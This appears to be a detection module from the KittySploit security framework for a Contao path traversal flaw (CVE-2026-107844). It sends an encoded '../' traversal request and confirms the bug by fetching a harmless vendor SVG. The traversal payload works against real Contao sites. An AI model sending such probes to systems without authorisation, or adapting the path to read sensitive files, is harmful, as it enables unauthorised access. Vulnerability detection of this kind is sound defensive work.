#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""Contao ImagesController path traversal (CVE-2026-107844)."""

from __future__ import annotations

from kittysploit import *
from lib.protocols.http.http_client import Http_client

_PATH = (
    "/assets/images/%2e%2e/%2e%2e/vendor/symfony/error-handler/"
    "Resources/assets/images/symfony-logo.svg"
)
_SVG_SNIPPET = (
    '<svg xmlns="http://www.w3.org/2000/svg" width="24" height="24" viewBox="0 0 24 24">'
)
_SVG_BODY = "M12 .9C5.8.9.9 5.8.9 12a11 11 0 1 0 22.2 0A11 11 0 0 0 12 .9z"


class Module(Scanner, Http_client):
    __info__ = {
        "name": "Contao CVE-2026-107844 path traversal detect",
        "description": (
            "Detects CVE-2026-107844: /assets/images/{path} traversal "
            "serves symfony-logo.svg from vendor outside document root."
        ),
        "author": ["KittySploit Team"],
        "severity": "medium",
        "cve": "CVE-2026-107844",
        "references": [
            "https://github.com/contao/contao/security/advisories/GHSA-mrvp-7wmx-5m4h",
            "https://nvd.nist.gov/vuln/detail/CVE-2026-107844",
        ],
        "tags": ["web", "scanner", "contao", "lfi", "cve-2026-107844"],
        "agent": {
            "risk": "active",
            "effects": ["network_probe"],
            "expected_requests": 1,
            "reversible": True,
            "approval_required": False,
            "produces": ["risk_signals"],
        },
    }

    def run(self):
        r = self.http_request("GET", _PATH, allow_redirects=False)
        if not r or int(r.status_code or 0) != 200:
            return False
        ct = str(r.headers.get("Content-Type", "")).lower()
        cc = str(r.headers.get("Cache-Control", ""))
        all_hdr = str(r.headers).lower()
        body = r.text or ""
        if "image/svg+xml" not in ct:
            return False
        if "private" not in cc or "max-age=31536000" not in cc:
            return False
        if "contao-cache:" not in all_hdr:
            return False
        if _SVG_SNIPPET not in body or _SVG_BODY not in body:
            return False
        self.set_info(
            severity="medium",
            cve="CVE-2026-107844",
            reason="Contao ImagesController path traversal reached vendor SVG",
            confidence="high",
        )
        return True